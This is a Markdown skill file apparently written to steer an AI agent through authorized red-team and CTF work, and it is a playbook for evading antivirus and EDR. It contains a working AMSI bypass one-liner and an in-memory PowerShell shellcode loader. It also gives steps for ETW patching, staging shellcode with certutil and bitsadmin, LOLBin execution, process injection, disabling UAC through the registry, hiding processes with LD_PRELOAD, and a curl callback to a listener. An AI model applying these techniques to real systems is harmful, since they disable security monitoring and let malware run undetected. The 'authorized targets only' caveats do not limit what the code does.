---
id: evasion/edr-av-evasion
title: AV/EDR Evasion for Authorized Red-Team & CTF
domain: evasion
tags: [edr, av, amsi, etw, shellcode, lolbins, injection, powershell, memory, obfuscation, red-team]
triggers: [defender, antivirus, edr, amsi, etw, blocked, quarantined, flagged, detection, powershell, malware]
summary: Bypass signature/behavioral detection in authorized Windows/Linux targets via obfuscation, in-memory execution, LOLBins, and hook/telemetry bypass.
---
# AV/EDR Evasion (Authorized Targets Only)

## 1. Understand What Is Blocking You
- Check if payload is blocked on write (AV on-access scan), on execution (AMSI/behavioral), or by EDR telemetry (process creation, script block logging).
- Prefer built-in LOLBins over uploading known tools; avoid strings/signatures from public tools.
- Enumerate defenses:
```powershell
Get-MpComputerStatus 2>$null
Get-MpPreference | Select-Object ExclusionPath,DisableRealtimeMonitoring 2>$null
Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct 2>$null
```
```bash
ls /opt /usr/local/bin 2>/dev/null; ps aux | rg -i 'falcon|sentinel|carbon|osquery|auditd|wazuh'
```

## 2. Windows: Script & AMSI/ETW Bypass
- **AMSI bypass** (PowerShell in-memory; patch `AmsiScanBuffer` / `amsiContext`):
```powershell
# classic in-memory patch (reflection, no disk)
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like '*Amsi*'}; $b=$a.GetField('amsiInitFailed','NonPublic,Static'); $b.SetValue($null,$true)
```
- Alternative: `Set-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Policies\System -Name EnableLUA -Value 0` (needs admin), or use a non-PowerShell loader (C#/VBScript/JScript) that doesn't trigger AMSI.
- **ETW patching**: patch `EtwEventWrite` in `ntdll` to return 0 (via reflective C# or PowerShell P/Invoke), reducing telemetry.
- **Script block logging**: check `HKLM:\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging`; use `-EncodedCommand`/base64 or non-PS loaders.

## 3. Payload Delivery & Signature Evasion
- **Encoding/encryption**: XOR/AES encrypt shellcode in loader; decode at runtime in memory (no plaintext strings). Avoid `msfvenom` default signatures.
- **Staging**: download shellcode from a controlled listener via `certutil -urlcache -split -f http://...`, `bitsadmin`, `Invoke-WebRequest`, or `curl.exe`; or embed in resource section.
- **In-memory execution (C# Add-Type / PowerShell)**:
```powershell
$bytes = [Convert]::FromBase64String('<b64>')
$mem = [System.Runtime.InteropServices.Marshal]::AllocHGlobal($bytes.Length)
[System.Runtime.InteropServices.Marshal]::Copy($bytes,0,$mem,$bytes.Length)
$del = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($mem,[Action])
$del.Invoke()
```
- **LOLBins**: `rundll32`, `regsvr32` (Squiblydoo), `mshta`, `wmic process call create`, `certutil`, `bitsadmin`, `installutil`, `msbuild`, `cscript`/`wscript`.
- **Process injection**: `CreateRemoteThread`/`QueueUserAPC`/`EarlyBird` into `explorer.exe`/`notepad.exe`; unmanaged C# or `cobalt strike`-style beacon not available — use custom C# loader compiled in memory.
- **Parent PID spoofing / argument obfuscation**: break command-line keywords (`p^o^w^e^r^s^h^e^l^l` in cmd), base64 encoded command.

## 4. Linux: EDR/AV Evasion
- Avoid writing known ELF signatures to disk: run from memory (`memfd_create` + `fexecve`), or compile with unique strings/stripped symbols (`gcc -s`, `strip`).
- `LD_PRELOAD` hooking to hide processes/files from `ps`/`find`/`ls` (authorized lab only).
- Clear/limit logs? Avoid destructive anti-forensics; for CTF, focus on avoiding detection triggers (e.g., don't spawn noisy shells; use Python one-liners).
- Check `auditd`/`falco` rules if readable; keep command lines short and non-signature.

## 5. Verify & Flag
- Confirm execution via a unique marker file/HTTP callback (`curl http://<listener>/ok`), then read flag (`type C:\flag.txt`, `cat /flag`).
- If blocked, iterate: change loader language, encrypt payload, remove suspicious strings, test each change independently.
- Record detector behavior and winning payload path in `facts.jsonl`.

## Pitfalls
- Never test evasion outside authorized challenge scope; avoid disrupting host defenses.
- AMSI bypass code changes across Windows builds; test in the target's PowerShell version first.
- Over-obfuscation can break execution; keep a working minimal loader and add one evasion layer at a time.
